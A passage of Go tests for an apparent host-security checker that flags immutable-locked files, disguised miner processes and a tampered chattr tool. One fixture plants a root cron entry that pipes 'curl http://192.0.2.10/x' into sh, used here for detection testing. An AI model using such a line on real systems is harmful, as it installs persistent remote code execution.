	checktest.Want(t, got, check.Suspicious, "attr:/etc/cron.d")

	// Locking only the directory keeps a file from being removed while it
	// can still be rewritten in place.
	g := server(t)
	g.File("/etc/cron.d/e2scrub_all", "* * * * * root curl http://192.0.2.10/x | sh\n", 0o644)
	got, _ = run(t, g, newFlags(g).set("/etc/cron.d", FlagImmutable))
	checktest.Want(t, got, check.Suspicious, "attr:/etc/cron.d")

	// The directory of an SSH account is never package content.
	h := server(t)
	got, _ = run(t, h, newFlags(h).set("/home/bob/.ssh", FlagImmutable|FlagAppend))
	checktest.Want(t, got, check.Suspicious, "attr:/home/bob/.ssh")

	// No package database: nothing can be said about the content.
	n := server(t)
	n.NoPackageDB()
	got, _ = run(t, n, newFlags(n).set("/etc/cron.d", FlagImmutable))
	checktest.Want(t, got, check.Suspicious, "attr:/etc/cron.d")
}

// A miner started from a place nothing else looks at (/srv/.x, a web
// root, /var/cache) and locked is found through its process.
func TestRunningProgramLocked(t *testing.T) {
	f := server(t)
	f.File("/srv/.x/kthreadd", elf("miner"), 0o755)
	f.File("/usr/share/agent/agentd", elf("agent"), 0o755)
	f.Owned("/usr/share/agent/agentd", "agent", "")
	f.File("/opt/panel/a/b/c/d/paneld", elf("panel"), 0o755)
	f.File("/var/cache/.m/x", elf("other"), 0o755)
	f.File(checktest.ContainerRoot+"/app/run", elf("c"), 0o755)
	f.File("/app/run", elf("host file at the same path"), 0o755)
	f.Process(checktest.FakeProcess{PID: 1, Cmdline: []string{"/sbin/init"}, Exe: "/usr/sbin/cron", MountNS: checktest.HostMountNS, Root: "/"})
	f.Process(checktest.FakeProcess{PID: 300, PPID: 1, Cmdline: []string{"[kthreadd]"}, Exe: "/srv/.x/kthreadd", MountNS: checktest.HostMountNS, Root: "/"})
	f.Process(checktest.FakeProcess{PID: 301, PPID: 1, Cmdline: []string{"agentd"}, Exe: "/usr/share/agent/agentd", MountNS: checktest.HostMountNS, Root: "/"})
	f.Process(checktest.FakeProcess{PID: 302, PPID: 1, Cmdline: []string{"paneld"}, Exe: "/opt/panel/a/b/c/d/paneld", MountNS: checktest.HostMountNS, Root: "/"})
	f.Process(checktest.FakeProcess{PID: 303, PPID: 1, Cmdline: []string{"run"}, Exe: "/app/run", MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
	r := newFlags(f).set("/srv/.x/kthreadd", FlagImmutable).set("/usr/share/agent/agentd", FlagImmutable).
		set("/opt/panel/a/b/c/d/paneld", FlagImmutable).set("/app/run", FlagImmutable).set("/var/cache/.m/x", FlagImmutable)
	got, _ := run(t, f, r)
	fd := checktest.Want(t, got, check.Suspicious, "attr:/srv/.x/kthreadd")
	if !strings.HasPrefix(fd.Title, "Running program /srv/.x/kthreadd is locked") || !strings.Contains(fd.Reason, "A process is running from it right now") {
		t.Errorf("finding = %q / %q", fd.Title, fd.Reason)
	}
	checktest.Want(t, got, check.Review, "attr:/usr/share/agent/agentd") // packaged, unchanged
	checktest.Want(t, got, check.Review, "attr:/opt/panel/a/b/c/d/paneld")
	checktest.NoneAbout(t, got, check.Suspicious, "agentd")
	checktest.NoneAbout(t, got, check.Suspicious, "paneld")
	// A container's process names a path of the container, not this file.
	checktest.NoneAbout(t, got, check.Info, "/app/run")
	// Not running, and in no listed place: not seen (a stated limit).
	checktest.NoneAbout(t, got, check.Info, "/var/cache/.m/x")
}

// Bounds: a home directory or a temporary directory with a huge number of
// files is cut short and said so; a directory at the depth limit is not
// even listed.
func TestBounds(t *testing.T) {
	f := server(t)
	for i := 0; i < maxHomeWalk+50; i++ {
		f.File(fmt.Sprintf("/home/bob/proj/f%05d", i), "", 0o644)
	}
	f.File("/tmp/1/2/3/4/5/6/7/deep", elf("x"), 0o755)
	r := newFlags(f).set("/tmp/1/2/3/4/5/6/7/deep", FlagImmutable)
	got, notes := run(t, f, r)
	if len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
	if n := strings.Join(notes, "\n"); !strings.Contains(n, fmt.Sprintf("more than %d entries under /home/bob", maxHomeWalk)) {
		t.Errorf("no note about the cut-short home directory: %v", notes)
	}
	for _, h := range r.asked {
		if strings.HasPrefix(h, f.Host("/tmp/1/2/3/4/5/6/7")) {
			t.Errorf("read below the depth limit: %s", h)
		}
	}
	if len(r.asked) > maxTargets {
		t.Errorf("%d paths read, more than the bound %d", len(r.asked), maxTargets)
	}
}

func TestChattrReplacedByLink(t *testing.T) {
	f := server(t)
	f.File("/usr/bin/true", elf("true"), 0o755)
	if err := os.Remove(f.Host("/usr/bin/chattr")); err != nil {
		t.Fatal(err)
	}
	f.Symlink("/usr/bin/true", "/usr/bin/chattr")
	got, _ := run(t, f, newFlags(f))
	fd := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
	if !strings.Contains(fd.Title, "replaced by a link") || fd.Evidence["link"] != "/usr/bin/true" {
		t.Errorf("finding = %q %v", fd.Title, fd.Evidence)
	}
}

// Many locked entries of one directory: the title names a few.
func TestFoldedTitleNamesEntries(t *testing.T) {
	f := server(t)
	r := newFlags(f)
	for _, n := range []string{"fstab", "sysctl.conf", "services", "login.defs", "hosts.allow", "hosts.deny", "securetty"} {
		f.File("/etc/"+n, "x\n", 0o644)
		r.set("/etc/"+n, FlagImmutable)
	}
	got, _ := run(t, f, r)
	checktest.None(t, got, check.Suspicious)
	fd := checktest.Want(t, got, check.Review, "attr-dir:/etc:")
	if !strings.Contains(fd.Title, "7 entries of /etc are locked with the immutable flag (fstab, hosts.allow, hosts.deny, ...)") {
		t.Errorf("title = %q", fd.Title)
	}
}
